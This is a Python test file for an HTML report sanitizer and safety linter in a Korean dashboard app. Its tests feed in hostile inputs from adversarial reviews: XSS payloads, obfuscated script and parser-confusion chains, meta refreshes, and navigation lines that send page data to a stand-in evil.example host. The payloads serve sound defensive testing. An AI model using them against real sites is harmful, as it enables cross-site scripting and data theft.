# -*- coding: utf-8 -*-
"""HTML 리포트(상태 v3, 2026-12-05) — 정규화 · 안전 정리 · 직접 적힌 숫자 검사 · 모델 출력 읽기 · 부분 바꾸기 · 턴(가짜 LLM) · API(SSE · 버전 ·
되돌리기 · 저장 · 새로고침 · 스냅숏 · 게시판 · 보관소 · 메일 · 옛 v2 그대로). 실제 LLM · 실 DB 없음(격리 DB + 패치).

HTML reports (state v3, 2026-12-05): normalization, sanitizing, the typed-number check, reading model output, edit blocks,
turns (fake LLM) and the API (SSE, versions, undo, save, refresh, snapshot, boards, library, mail, v2 untouched). No real LLM
or real DB (isolated DB plus patches)."""
import json
import unittest
from contextlib import ExitStack
from unittest.mock import patch

import httpx
from fastapi import FastAPI

from db_fixture import isolate_db
from app import access, boards, boards_api, report_agent, report_dash as rd, report_html as rh, reports_api

COLS = ["지점", "월", "매출", "목표"]
ROWS = [["강남", "2025-01", 12345, 10000], ["광주", "2025-01", 6789, 7000],
        ["강남", "2025-02", 23456, 20000], ["광주", "2025-02", 5432, 6000]]
SQL = "SELECT * FROM (SELECT branch, month, sales, target FROM sales) AS _q LIMIT 200"
PAGE = """<!DOCTYPE html>
<html lang="ko"><head><meta charset="utf-8"><title>지점 매출 보고서</title><style>.k{font-size:24px;width:12345px}</style></head>
<body><h1>지점 매출</h1><div class="k" id="total"></div><canvas id="c1"></canvas>
<script>AI365.render(function () { var rows = AI365.rows('s1');
  document.getElementById('total').textContent = AI365.fmt(AI365.sum(rows, '매출'));
  var g = AI365.group(rows, '지점', '매출');
  AI365.chart('c1', {type: 'bar', data: {labels: g.map(function (d) { return d.key; }), datasets: [{data: g.map(function (d) { return d.value; })}]}}); });</script>
</body></html>"""


# 4차 검토(정리 · 검사)의 재현 입력 / reproduction inputs from the round-4 review of the sanitizer
# F3: '@import' 를 공백으로 지우면 '</style ' 끝 태그가 생겨 정리를 겹칠 때마다 구조가 바뀌던 4단 사슬(검토자의 api_e2e.py CHAIN)
# F3: the four-level chain where a space left by '@import' completed a '</style ' end tag on every further pass (the reviewer's CHAIN)
CHAIN = ('<style></style@import a;><xmp></style>\n<!--\n</xmp>\n<style></style@import b;><textarea></style>\n<title>\n</textarea>\n'
         '<style></style@import c;><noscript></style>\n<noembed>\n</noscript>\n<style></style@import d;><svg></style>\n</noembed>\n</title>\n-->\n'
         '<script>fe<x></x>tch("//e/F3-api")</script>\n')
# 검토자의 퍼즈 토큰(fuzz_e2e.py) / the reviewer's fuzz tokens
FUZZ_TOKENS = ["<svg>", "</svg>", "<math>", "</math>", "<svg/>", "<foreignObject>", "</foreignObject>", "<desc>", "</desc>", "<title>", "</title>",
               "<mi>", "</mi>", "<annotation-xml encoding=text/html>", "</annotation-xml>", "<p>", "</p>", "</br>", "<div>", "</div>", "<b>", "</b>",
               "<font color=1>", "<font ='color'>", "<font face>", "<font x=color>", "<font>", "<table>", "<select>", "<style>", "</style>",
               "<textarea>", "</textarea>", "<xmp>", "</xmp>", "<!--", "-->", "<![CDATA[", "]]>", "<x>", "</x>", "<g>", "</g>", "<template>",
               "</template>", "<img src=x onerror=a1()>", "<a href=javascript:a2()>", "<a href='//e'>", " ", "\n", "a", "<", ">", "&lt;", "&amp;",
               "<script>a3(1)</script>", "<script>fe<x></x>tch()</script>", "<script>", "</script>", "<script/>", "</style@import x;>",
               "<noembed>", "</noembed>", "<iframe>", "</iframe>", "<meta charset=x>", "<plaintext>", "<object>", "<embed>", "<br>", "<h1>"]


def state3(html="", title="새 대시보드"):
    return rh.normalize({"title": title, "html": html, "sources": [{"columns": COLS, "rows": ROWS, "sql": SQL, "tables": ["sales"], "label": "지점 매출"}]})


def streamer(*texts, seen=None):
    """llm.stream 대역 — 부를 때마다 다음 글을 97자씩 흘린다 / a stand-in for llm.stream that yields the next text in 97-char chunks"""
    queue = list(texts)

    def stream(prompt, system=None, tier="main"):
        if seen is not None:
            seen.append(prompt)
        text = queue.pop(0)
        return iter([text[i:i + 97] for i in range(0, len(text), 97)])
    return stream


def calls(*items, text=""):
    return {"calls": [{"name": n, "args": a} for n, a in items], "text": text}


def doc(summary="지점별 매출을 한 장에 정리했습니다", page=PAGE):
    return f"<!-- summary: {summary} -->\n{page}"


def mine(html, title="지점 매출 보고서", owner="", **extra):
    """이 소유자가 쓴(서명한) 화면이 있는 상태 / a state whose page this owner wrote (signed)"""
    return rh.signed_by({**state3(rh.sanitize(html), title), **extra}, owner)


class StateTests(unittest.TestCase):
    def test_normalize_keeps_the_v3_shape_sanitizes_and_defaults(self):
        st = rh.normalize({"html": '<link rel="stylesheet" href="https://cdn.example/x.css"><h1>hi</h1>', "sources": [{"columns": COLS, "rows": ROWS}, {"columns": []}],
                           "charts": [{"x": "지점"}], "summary": "s" * 400})
        self.assertEqual(sorted(st), ["author", "html", "sig", "sources", "summary", "title", "v"])   # 차트 · KPI 같은 v2 조각은 없다 / no v2 pieces
        self.assertEqual((st["v"], st["title"], len(st["sources"]), len(st["summary"])), (3, "새 대시보드", 1, rh.MAX_SUMMARY))
        self.assertEqual(st["sources"][0]["types"]["매출"], "number")
        self.assertEqual(st["html"], "<h1>hi</h1>")                                          # 외부 CSS 링크는 걷어 낸다 / the external stylesheet goes
        self.assertTrue(rd.is_html(st) and not rd.is_html(rd.normalize_state({})))
        self.assertEqual(rd.normalize_any(st), st)
        self.assertEqual(rd.normalize_any({"v": 2, "charts": [], "sources": []})["v"], 2)

    def test_snap_versions_and_saved_data_round_trip(self):
        st = state3(PAGE, "보고서")
        self.assertEqual(rd._snap(st), {"v": 3, "title": "보고서", "html": st["html"], "summary": "", "author": "", "sig": ""})
        later = {**st, "html": "<p>later</p>", "sources": st["sources"] + [rd.norm_source({"columns": ["a"], "rows": [[1]]}, {"s1"})]}
        back = rd.version_state(rd._snap(st), later)
        self.assertEqual((back["html"], len(back["sources"])), (st["html"], 2))             # 그 시점의 HTML · 지금 데이터 / that page, current data
        data = rh.post_data(st)
        self.assertEqual((data["type"], data["v"], data["html"], data["title"]), ("dashboard", 3, st["html"], "보고서"))
        self.assertEqual(rd.state_of(data)["html"], st["html"])                              # 옛 변환(타일 → 차트)을 타지 않는다 / not the legacy tile conversion
        tile = data["items"][0]
        self.assertEqual((tile["title"], tile["chart"]["x"][:2]), ("지점 매출", ["강남", "광주"]))   # 옛 소비자용 미리보기 타일 / the legacy preview tile
        self.assertEqual(rh.title_of("<title> 지점 &amp; 월 </title>"), "지점 & 월")


class SafetyTests(unittest.TestCase):
    def test_sanitize_strips_outbound_markup_and_is_idempotent(self):
        raw = ('<meta http-equiv="refresh" content="0;url=https://evil.example"><meta http-equiv="Content-Security-Policy" content="img-src data:">'
               '<base href="https://evil.example/"><iframe src="https://evil.example"></iframe><object data="x.swf"></object><embed src="y">'
               '<img src="https://evil.example/p.png"><img src="data:image/png;base64,AAAA"><a href="//evil.example/x">a</a><a href="#top">b</a>'
               '<a href="javascript:alert(1)">c</a><style>@import url(https://f.example/x.css); .b{background:url("https://evil.example/b.png")}</style>')
        out = rh.sanitize(raw)
        for bad in ("refresh", "<base", "<iframe", "<object", "<embed", 'src="https://', 'href="//', "javascript:", "@import", "https://evil.example/b.png"):
            self.assertNotIn(bad, out)
        for kept in ("Content-Security-Policy", 'src="data:image/png', 'href="#top"', "data-blocked-src", "data-blocked-href"):
            self.assertIn(kept, out)
        self.assertEqual(rh.sanitize(out), out)

    def test_safety_issues_names_blocked_features_but_not_plain_property_names(self):
        self.assertEqual(rh.safety_issues(PAGE), [])
        bad = "<script>fetch('/api/x'); localStorage.x = 1; window.location.href = 'https://x'; eval('1'); alert(1); document.write('x')</script>"
        self.assertEqual(rh.safety_issues(bad), ["페이지 이동(location)", "네트워크 기능(fetch 등)", "저장소(localStorage 등)", "eval · new Function",
                                                 "alert · confirm · prompt", "document.write"])
        self.assertEqual(rh.safety_issues("<script>var r = {location: '서울'}; console.log(r.location);</script>"), [])
        self.assertEqual(rh.safety_issues('<button onclick="location.href=\'x\'">x</button>'), ["페이지 이동(location)"])
        self.assertEqual(rh.safety_issues('<link rel="dns-prefetch" href="//x.example">'), ["외부 문서를 부르는 태그(link · iframe · object 등)", "외부 주소(http · //) 또는 javascript: 주소"])


class ScannerTests(unittest.TestCase):
    def test_adversarial_input_stays_linear(self):
        # 적대 검토 M2: 닫히지 않은 태그 · 따옴표 · 주석 · 스크립트를 20만 자까지 / unclosed tags, quotes, comments and scripts up to 200 K
        import time as _t
        src = state3()["sources"]
        for chunk in ("<meta http-equiv=refresh ", "<iframe ", '<a href="https://x ', "<!-- ", "<script>", "<style>", "<", '<img src="'):
            page = chunk * (rh.MAX_HTML // len(chunk))
            t0 = _t.monotonic()
            rh.sanitize(page)
            rh.safety_issues(page)
            rh.number_hits(page, src)
            self.assertLess(_t.monotonic() - t0, 3.0, chunk)

    def test_browser_parity_cases(self):
        # 엔티티 · 공백으로 숨긴 스킴, 짧은 주석, iframe 본문, 스크립트 안의 글(L9) / hidden schemes, short comments, iframe bodies, script text
        self.assertIn('data-blocked-href=""', rh.sanitize('<a href="&#106;avascript:alert(1)">a</a>'))
        self.assertIn('data-blocked-href=""', rh.sanitize('<a href="ht&#x74;ps://evil.example">a</a>'))
        self.assertIn('data-blocked-href=""', rh.sanitize('<a href="java	script:x()">a</a>'))
        self.assertIn('data-blocked-srcset=""', rh.sanitize('<img srcset="a.png 1x, https://evil.example/b.png 2x">'))
        self.assertIn('data-blocked-href=""', rh.sanitize('<!--><a href="https://evil.example">x</a>-->'))   # <!--> 는 바로 닫힌다 / <!--> closes at once
        self.assertEqual(rh.sanitize("<iframe><script>x()</script></iframe><p>ok</p>"), "<p>ok</p>")
        js = "<script>var s = '<b class=\"x\">'; if (a < b) go();</script>"
        self.assertEqual(rh.sanitize(js), js)                                                # 스크립트 본문은 그대로 / script bodies stay
        hidden = "<script>var s = '<link href=\"https://x\">';</script>"                     # 밖을 부르는 태그 글자만 무력화(2차 검토) / only reaching-out tag text is neutralized
        self.assertEqual(rh.sanitize(hidden), hidden.replace("<link", "&lt;link"))
        self.assertEqual(rh.sanitize('<meta http-equiv="refresh" content="0;url=x>y"><p>z</p>'), "<p>z</p>")   # 따옴표 안의 > / a quoted >
        self.assertEqual(rh.number_hits("<p>" + "9" * 5000 + "</p>", state3()["sources"]), [])   # 긴 숫자(L2) / a huge number

    def test_signatures_mark_who_wrote_the_page(self):
        st = mine(PAGE, owner="7")
        self.assertTrue(rh.verified(st) and rh.trusted(st, "7") and not rh.foreign(st, "7"))
        self.assertTrue(rh.foreign(st, "8") and not rh.trusted(st, "8"))                     # 남이 쓴 화면 / someone else's page
        self.assertTrue(rh.foreign({**st, "html": st["html"] + "<p>x</p>"}, "7"))             # 고친 HTML 은 서명이 깨진다 / an edited page loses it
        self.assertTrue(rh.foreign({**st, "author": "8"}, "8"))                               # 쓴 사람을 바꿔 적어도 / relabeling the author fails
        self.assertEqual(rh.post_data(st)["sig"], st["sig"])
        self.assertEqual(rh.with_snap(rh.snap(st), state3())["sig"], st["sig"])
        # 2차 검토: 신원과 HTML 의 경계를 옮겨 붙여도(신원에 줄바꿈) 서명이 맞지 않는다 / moving the boundary into the identity fails
        head, tail = st["html"].split("\n", 1)
        self.assertFalse(rh.verified({**st, "author": "7\n" + head, "html": tail}))
        # 받은 그대로의 HTML 로 본다: 정리하면 같아지는 글(지워질 link 를 끼움)도 서명이 맞지 않는다 / checked as received, before cleaning
        sent = {**st, "html": st["html"].replace("<h1>", '<link rel="x"><h1>', 1)}
        self.assertTrue(rh.verified(rh.normalize(sent)) and not rh.verified_raw(sent) and rh.verified_raw(st))

    def test_round2_tokenizer_parity_and_neutralized_leftovers(self):
        # 2차 검토 N3 · L9: 브라우저 토크나이저와 어긋나던 곳 / where the scanner used to disagree with the browser tokenizer
        cases = {
            '<<iframe></iframe>a href="javascript:alert(1)">x</a>': '&lt;a href="javascript:alert(1)">x</a>',   # 지운 태그 양옆이 붙지 않는다(N3) / no joined tag
            '<script"x><a href="javascript:alert(1)">y</a></script>': '<script"x><a data-blocked-href="">y</a></script>',   # 이름이 더 길면 스크립트가 아니다 / a longer name is no script
            '<a x=y z=" href=javascript:alert(1) ">k</a>': '<a x=y z=" data-blocked-href="" ">k</a>',   #   는 HTML 공백이 아니다 / nbsp is no HTML whitespace
            '<meta style="@import x" title=" http-equiv=refresh content=0;url=//e ">': '<meta style=";" title=" http-equiv=refresh content=0;url=//e ">',   # 따옴표가 깨지지 않는다 / quoting holds
            "<style>x<@import a;/style><b>c</b></style>": "<style>x<;/style><b>c</b></style>",   # 지운 자리가 '</style' 이 되지 않는다 / no new end tag
            '<a href="/\\evil.example/x">k</a>': '<a data-blocked-href="">k</a>',               # '/\' 는 '//' / '/\' reads as '//'
            "İİ<style>a{}</style><meta http-equiv=refresh content=0>": "İİ<style>a{}</style>",   # 'İ' 로 위치가 어긋나지 않는다 / no index drift
            '<svg><style><meta http-equiv="refresh" content="0;url=//e"></style></svg>': '<svg><style>&lt;meta http-equiv="refresh" content="0;url=//e"></style></svg>',
            "<title>a</titlex><meta http-equiv=refresh content=0></title>": "<title>a</titlex>&lt;meta http-equiv=refresh content=0></title>",
        }
        for raw, want in cases.items():
            out = rh.sanitize(raw)
            self.assertEqual(out, want, raw)
            self.assertEqual(rh.sanitize(out), out, raw)                                    # 멱등 / idempotent
        # 이중 이스케이프 안의 </script> 는 끝이 아니다: 진짜 끝 뒤의 meta 는 태그로 보고 지운다 / '</script>' inside a double escape is no end
        dbl = "<script><!--<script></script>\nvar s = '<textarea>';\n</script>\n<meta http-equiv=\"refresh\" content=\"0;url=https://e/\">\n</textarea>"
        self.assertNotIn("refresh", rh.sanitize(dbl))
        nav = "페이지 이동(location)"
        for page in ("<script>/*</scripts>*/ location.href='x'</script>",                      # '</scripts>' 는 끝 태그가 아니다 / not an end tag
                     "<svg><script>location&#46;href='//e'</script></svg>",                       # svg 안은 엔티티가 풀린다 / entities decode inside svg
                     '<svg><style><meta http-equiv="refresh" content="0;url=//e"></style></svg>',
                     "<script>var location = '#x';</script>"):                                  # 맨 바깥 var 는 이동한다 / a top-level var navigates
            self.assertIn(nav, rh.safety_issues(page), page)
        self.assertEqual(rh.safety_issues("<script>function f() { let location = 1; return location; }</script>"), [])   # 지역 이름(N5) / a local name

    def test_round3_scripts_inside_svg_or_math_are_blocked(self):
        # 3차 검토 L9(b): svg 스크립트는 자식 글만 이어 붙여 돌아(al<x></x>ert → alert) 검사를 피한다 → 막는 문제 + 정리에서 지운다
        # An svg script runs only its child text, so it dodges the check: a blocking issue, and sanitizing removes it
        self.assertIn(rh.ISSUE_FOREIGN_SCRIPT, rh.HARD_ISSUES)
        for page in ("<svg><script>al<x></x>ert(1)</script></svg>", "<svg><script>al<!---->ert(1)</script></svg>",
                     "<math><script>x()</script></math>", "<svg x=a/><script>x()</script>",   # 따옴표 없는 값의 '/' 는 스스로 닫기가 아니다 / not self-closing
                     # 통합 지점 안의 HTML · 다른 이름의 끝 태그로 셈을 속여도 그 뒤는 계속 안으로 본다
                     # HTML inside an integration point or a mismatched end tag cannot talk it out of svg
                     "<svg><foreignObject><div></foreignObject></svg></div></foreignObject><script>al<x></x>ert(1)</script>",
                     "<svg></math><script>x()</script>",
                     # 지우는 <meta>(빠져나오는 태그)는 정리 뒤 구조에 들지 않는다 / a dropped breakout <meta> does not shape the cleaned page
                     '<svg><meta http-equiv="refresh" content="0"><script>x()</script>'):
            self.assertIn(rh.ISSUE_FOREIGN_SCRIPT, rh.safety_issues(page), page)
            out = rh.sanitize(page)
            self.assertNotIn("<script", out.lower(), page)
            self.assertEqual(rh.sanitize(out), out, page)
        # 원문 본문 · CDATA 로 숨긴 속임수는 정리가 그 숨김 자체를 없앤다(4차 검토 F2): title 본문의 '<' 는 &lt;, CDATA 는 지워져 '</svg>' 가 진짜로 닫는다
        # Tricks hidden in a raw body or CDATA lose their hiding place (round-4 F2): the title body's '<' is escaped and CDATA goes
        for page, keep in (("<svg><g><title><div></title></svg></div></g><script>al<x></x>ert(1)</script>", "<title>&lt;div></title></svg>"),
                           ("<svg><![CDATA[ > </svg> ]]><script>al<x></x>ert(1)</script>", "<svg> </svg> ]]><script>")):
            out = rh.sanitize(page)
            self.assertIn(keep, out, page)
            self.assertEqual(rh.sanitize(out), out, page)
            self.assertFalse(any(inside and info[0] == "script" for kind, _t, info, inside, _d, _o in rh._walk(out) if kind == "tag"), page)
        ok = ('<svg viewBox="0 0 10 10"><title>아이콘</title><path d="M0 0h10"/></svg><svg/><div><svg><circle r="2"/></div>'
              '<p>빠져나오는 태그 / a breakout tag</p><script>AI365.render(function () {});</script>')
        self.assertEqual((rh.safety_issues(ok), rh.sanitize(ok)), ([], ok))                  # 닫힌 svg · 빠져나온 뒤의 스크립트는 그대로 / scripts after closed or left svgs stay
        hidden = "<svg><style><script>al<x></x>ert(1)</script></style></svg>"                # 원문 본문에 숨은 스크립트 / a script hidden in a raw body
        self.assertEqual(rh.sanitize(hidden), "<svg><style>&lt;script>al&lt;x>&lt;/x>ert(1)&lt;/script></style></svg>")

    def test_round4_review_reproductions(self):
        # 4차 검토(정리 · 검사): F1 · F2 · F6 · F3 사슬 · 정직한 화면 / round-4 review: F1, F2, F6, the F3 chain and honest pages
        # F1: <font> 속성 이름을 브라우저와 다르게 읽던 탈출 — 이제 <font> 로는 svg 를 나왔다고 보지 않는다 / <font> no longer counts as leaving svg
        for page in ('<svg><font ="color"><script>fe<x></x>tch("//e/A")</script></svg>', "<svg><font color=red><script>x()</script></svg>",
                     "<svg><font " + "a" * 100 + "color><script>fe<x></x>tch()</script></svg>"):
            self.assertIn(rh.ISSUE_FOREIGN_SCRIPT, rh.safety_issues(page), page)
            self.assertNotIn("<script", rh.sanitize(page), page)
        # F2: svg 안 CDATA 는 ']]>' 까지가 글인데 분해기는 첫 '>' 에서 끊었다 → CDATA 를 지워 뒤의 주석이 브라우저에게도 주석이 되게
        # F2: CDATA is removed, so the comment after it is a comment for the browser too
        cdata = "<svg><![CDATA[><!--]]><img src=x onerror=\"fetch('//e/cdata')\">-->"
        out = rh.sanitize(cdata)
        self.assertEqual(out, "<svg><!--]]><img src=x onerror=\"fetch('//e/cdata')\">-->")
        self.assertEqual([k for k, *_ in rh._segments(out)], ["tag", "comment"])            # img 는 주석 안 / the img sits in a comment
        styled = "<svg><style><![CDATA[</style><!--]]><img src=x onerror=\"fetch('//e/cdata4')\">-->"   # 같은 속임수를 svg <style> 안에서 / in an svg style
        self.assertEqual(rh.sanitize(styled), "<svg><style>&lt;![CDATA[</style><!--]]><img src=x onerror=\"fetch('//e/cdata4')\">-->")
        # F6: svg <style> 본문의 링크는 주소 정리를 지나갔다 → 본문의 '<' 를 모두 &lt; 로 / a link in an svg style body escaped URL cleaning
        out = rh.sanitize('<svg><style><p><a id=l href="https://evil.example/?d=SAMPLE">원문 보기</a></style></svg>')
        self.assertNotIn("<a ", out)
        self.assertIn("&lt;a id=l", out)
        # F3: 정리를 네 번 겹치면 구조가 바뀌던 사슬 — 이제 첫 정리가 고정점이다 / the four-pass chain: the first pass is already the fixed point
        once = rh.sanitize(CHAIN)
        again = once
        for _ in range(4):
            again = rh.sanitize(again[:rh.MAX_HTML])
        self.assertEqual((again, rh._sanitize_once(once)), (once, once))
        self.assertNotIn("</style ", once)                                                     # '@import' 자리가 끝 태그를 만들지 않는다 / no new end tag
        self.assertFalse(any(inside and info[0] == "script" for kind, _t, info, inside, _d, _o in rh._walk(once) if kind == "tag"))
        # 정직한 화면: svg <style> 에 '<' 나 CDATA 가 있어도 뒤의 스크립트는 막지 않는다 / honest pages with '<' or CDATA in an svg style keep their script
        for page in ('<svg viewBox="0 0 10 10"><style>.a{fill:red} /* a<b */</style><rect class="a"/></svg><p>x</p><script>AI365.render(function () {});</script>',
                     "<svg><style><![CDATA[ .a{fill:red} ]]></style></svg><script>AI365.render(function () {});</script>"):
            self.assertEqual(rh.safety_issues(page), [], page)
            self.assertIn("<script>AI365.render", rh.sanitize(page), page)

    def test_round4_navigation_lint_and_the_local_location_exception(self):
        # F4: 놓치던 이동 꼴 / navigation forms the check used to miss
        nav = rh.NAV
        evil = '"https://evil.example/?d="+encodeURIComponent(document.title)'
        for code in (f"location['href']={evil}", f"this.location={evil}", f"document.defaultView.location={evil}", f"window[`location`]={evil}",
                     f"open({evil},'_self')", f"window.open({evil})", f"navigation.navigate({evil})",
                     f"var a=document.createElement('a');a.href={evil};a.click()", f"// let\nlocation={evil}", f"var x={{}};x.let\nlocation={evil}",
                     "var m=document.createElement('meta');m.httpEquiv='refresh'"):
            self.assertIn(nav, rh.safety_issues(f"<script>{code}</script>"), code)
        # 정직한 화면은 걸리지 않는다 / honest code is not flagged
        for code in ("const location = row.지역; label.textContent = location;", "for (const location of rows) { draw(location); }",
                     "function f() { let location = 1; return location; }", "var o = {location: '서울'}; o.location = '부산';",
                     "panel.open(); dialog.open = true; isOpen(1); function open(x) { return x; }",
                     # 4차 재검토 오탐: 글 속 open ( · 객체 · 클래스 메서드 / round-4 recheck false positives
                     "var s = 'store open (09:00)';", "var ui = { open() { return 1; }, close(e) { return e; } };",
                     "class P { open(e) { this.on = e; } go() { this.open(1); } }"):
            self.assertEqual(rh.safety_issues(f"<script>{code}</script>"), [], code)
        for code in (f"self.open({evil})", f"frames.open({evil})", f"window.self.open({evil},'_self')"):
            self.assertIn(nav, rh.safety_issues(f"<script>{code}</script>"), code)

    def test_round4_recheck_summary_comment_stays_linear(self):
        # 4차 재검토: 요약 주석 정규식이 긴 공백 뒤 끝이 없으면 제곱으로 느려졌다(8,000칸 37초) / the summary regex went quadratic
        import time as _t
        began = _t.perf_counter()
        out = rh.parse_output("<!-- summary:" + " " * (rh.MAX_HTML - 20) + "x")
        self.assertLess(_t.perf_counter() - began, 1.0)
        self.assertEqual(out["summary"], "")
        self.assertEqual(rh.parse_output("<!-- summary: 지점별 매출을 봅니다 -->\n<!DOCTYPE html>\n<html><body>x</body></html>")["summary"],
                         "지점별 매출을 봅니다")

    def test_round4_regexes_and_parsing_stay_linear(self):
        # F5: 새로고침 정규식(19.9만 자에 122초였다) · 출력 읽기의 펜스 · 블록 표시도 한 번에 / the refresh rule and the output parser stay linear
        import time as _t
        n = rh.MAX_HTML
        for page in ("<script>http-equiv=" + " " * (n - 40) + "</script>", "<script>http-equiv=\"" + " " * (n - 40) + "</script>"):
            t0 = _t.monotonic()
            rh.safety_issues(page)
            self.assertLess(_t.monotonic() - t0, 1.0)
        for text in ("x" + " " * n + "y", "<<<<<<< SEARCH\nx\n" * (n // 17), "```html\n" + "<<<<<<< SEARCH\n" * (n // 15)):
            t0 = _t.monotonic()
            rh.parse_output(text)
            self.assertLess(_t.monotonic() - t0, 1.0, text[:20])
        # 펜스 · 블록 읽기는 옛 정규식과 같은 결과 / fences and blocks read as before
        self.assertEqual(rh._strip_fences("```html\n<p>a</p>\n```"), "<p>a</p>\n")
        self.assertEqual(rh._blocks("x\n<<<<<<< SEARCH\na\nb\n=======\nc\n>>>>>>> REPLACE\n<<<<<<< SEARCH\nd\n=======\n>>>>>>> REPLACE"),
                         [("a\nb\n", "c\n"), ("d\n", "")])

    def test_round4_sanitize_is_a_fixed_point_on_fuzzed_markup(self):
        # 검토자의 토큰 모음으로 만든 엉킨 마크업 — 한 번 정리한 결과는 다시 정리해도 같다(F3) / tangled markup from the reviewer's tokens: one pass is a fixed point
        import random
        rng = random.Random(4)
        for _ in range(1500):
            page = "".join(rng.choice(FUZZ_TOKENS) for _ in range(rng.randint(3, 28)))
            once = rh._sanitize_once(page)
            self.assertEqual(rh._sanitize_once(once), once, page)
            self.assertEqual(rh.sanitize(page), once, page)

    def test_round2_adversarial_inputs_stay_linear(self):
        import time as _t
        n = rh.MAX_HTML
        pages = [("<!-->" * (n // 5)), ("<!--x--!>" * (n // 9)), ("<!-- x -->" * (n // 10)), "<a " + 'x="y" ' * (n // 6) + ">",
                 "<a " + "\"'" * (n // 2) + ">", "<a b='" * (n // 6), "<script>" + "<!--<script>-->" * (n // 15) + "</script>",
                 "<script>" + "</scriptx" * (n // 9), "<style>url(" + " " * n + "</style>", '<p style="url(' + " " * n + '">x</p>', "< " * (n // 2),
                 "<script><!--</script>" * (n // 21), "<svg>" + "<foreignObject></foreignObject>" * (n // 32)]   # 3차 검토 M2 / round-3 M2
        for page in pages:
            t0 = _t.monotonic()
            rh.sanitize(page)
            rh.safety_issues(page)
            rh.number_hits(page, state3()["sources"])
            self.assertLess(_t.monotonic() - t0, 2.0, page[:30])


class NumberTests(unittest.TestCase):
    def test_typed_data_numbers_are_found_and_layout_numbers_are_not(self):
        src = state3()["sources"]
        self.assertEqual(rh.number_hits(PAGE, src), [])                                      # 스타일 안의 12345px 는 보지 않는다 / CSS is skipped
        page = ("<h1>2025년 지점 매출</h1><p>총 매출 48,022원, 목표 1,000 대비</p><p>강남 합계 35801</p>"
                "<script>var a = 23456; setTimeout(go, 1000); var w = 1200; var pad = 12;</script>")
        self.assertEqual(rh.number_hits(page, src), [("48,022", "매출 합계"), ("35801", "지점=강남 의 매출 합계"), ("23456", "매출 값")])
        small = [{**src[0], "rows": [["강남", "1월", 120, 1], ["광주", "1월", 300, 1]], "types": {"지점": "text", "월": "text", "매출": "number", "목표": "number"}}]
        self.assertEqual(rh.number_hits("<p>합계 420건, 강남 120건, 3곳</p>", small), [("420", "매출 합계"), ("120", "매출 최솟값")])   # 작은 정수는 화면 글의 집계 값만 / small integers: visible aggregates only
        self.assertEqual(rh.number_hits('<div data-v="48022"></div>', src), [])                 # 속성 값은 보지 않는다 / attribute values are skipped


class OutputTests(unittest.TestCase):
    def test_parse_output_reads_documents_blocks_fragments_and_fences(self):
        out = rh.parse_output("```html\n" + doc() + "\n```\n설명")
        self.assertEqual((out["kind"], out["summary"], out["html"].startswith("<!DOCTYPE html>"), out["html"].endswith("</html>")),
                         ("doc", "지점별 매출을 한 장에 정리했습니다", True, True))
        edit = rh.parse_output("<!-- summary: 제목을 바꿨습니다 -->\n<<<<<<< SEARCH\n<h1>지점 매출</h1>\n=======\n<h1>지점별 매출</h1>\n>>>>>>> REPLACE\n")
        self.assertEqual((edit["kind"], edit["blocks"], edit["summary"]), ("edit", [("<h1>지점 매출</h1>\n", "<h1>지점별 매출</h1>\n")], "제목을 바꿨습니다"))
        frag = rh.parse_output("<section><h1>x</h1></section>")
        self.assertTrue(frag["kind"] == "doc" and "<body>" in frag["html"])
        self.assertEqual(rh.parse_output("죄송합니다, 만들 수 없습니다")["kind"], "bad")
        self.assertEqual((rh.detect("<!-- summary: x -->\n<<<<<<< SEARCH"), rh.detect("<!-- summary: x -->"), rh.detect("<!DOCTYPE html>")), ("edit", "", "doc"))

    def test_apply_edits_exact_then_whitespace_loose_reports_misses_and_mends_seams(self):
        page = "<div>\n  <h1>지점 매출</h1>\n  <p>a</p>\n</div><p>a</p>"
        out, failed = rh.apply_edits(page, [("<h1>지점 매출</h1>", "<h1>새 제목</h1>"), ("<p>a</p>", "<p>b</p>"),
                                            ("<div>\n<h1>새 제목</h1>", "<div class='x'>\n<h1>새 제목</h1>"), ("<p>없는 글</p>", "x")])
        self.assertEqual(out, "<div class='x'>\n<h1>새 제목</h1>\n  <p>b</p>\n</div><p>a</p>")   # 첫 곳만 바꾼다 / only the first place changes
        self.assertEqual(failed, ["<p>없는 글</p>"])
        self.assertEqual(rh.repair_seams("<script>\n<script>var a=1;</script><style><style>.a{}</style>"), "<script>var a=1;</script><style>.a{}</style>")

    def test_the_writer_asks_for_aria_tabs_whose_panels_stay_in_the_dom(self):
        # PDF 인쇄가 ARIA 탭 표시로 패널을 찾아 펼친다(2026-12-05) / the PDF print finds and expands panels through the ARIA tab markers
        for want in ('role="tablist"', 'role="tab"', "aria-controls", 'role="tabpanel"', "hidden 속성이나 클래스로만 숨긴다", "패널을 지우거나 다시 만들지 않는다"):
            self.assertIn(want, rh.WRITER_SYSTEM)


class TurnTests(unittest.TestCase):
    def test_auto_writes_the_first_page_without_planning_and_streams_events(self):
        events = []
        with patch("app.llm.stream", side_effect=streamer(doc())), patch("app.llm.generate_calls", side_effect=AssertionError("no plan for auto")):
            out = rh.run_turn(state3(), [], "", None, emit=lambda k, d: events.append((k, d)), auto=True)
        st = out["state"]
        self.assertEqual((st["title"], st["summary"], st["html"]), ("지점 매출 보고서", "지점별 매출을 한 장에 정리했습니다", rh.sanitize(PAGE)))
        self.assertEqual([t["tool"] for t in out["trace"]], ["write_html", "check_html"])
        kinds = [k for k, _ in events]
        self.assertEqual(kinds[:2], ["phase", "html_start"])
        self.assertEqual(events[1][1], {"mode": "doc"})
        self.assertEqual("".join(d["text"] for k, d in events if k == "html_delta"), doc())   # 흘린 글을 이으면 모델 출력 그대로 / the deltas add up to the output
        self.assertEqual(out["reply"], "지점별 매출을 한 장에 정리했습니다")
        self.assertIn("total", out["timing"])

    def test_an_edit_turn_applies_blocks_and_keeps_the_dashboard_summary(self):
        base = mine(PAGE, summary="처음 요약")
        blocks = "<!-- summary: 제목을 바꿨습니다 -->\n<<<<<<< SEARCH\n<h1>지점 매출</h1>\n=======\n<h1>지점별 월 매출</h1>\n>>>>>>> REPLACE\n"
        seen = []
        with patch("app.llm.generate_calls", return_value=calls(("write_html", {"instruction": "제목을 지점별 월 매출로", "mode": "edit"}))), \
                patch("app.llm.stream", side_effect=streamer(blocks, seen=seen)):
            out = rh.run_turn(base, [{"role": "user", "text": "이전"}], "제목 바꿔 줘", None)
        self.assertIn("<h1>지점별 월 매출</h1>", out["state"]["html"])
        self.assertEqual((out["state"]["summary"], out["reply"]), ("처음 요약", "제목을 바꿨습니다"))
        self.assertIn("[지금 HTML]", seen[0])
        self.assertIn("[작업] 고치기", seen[0])
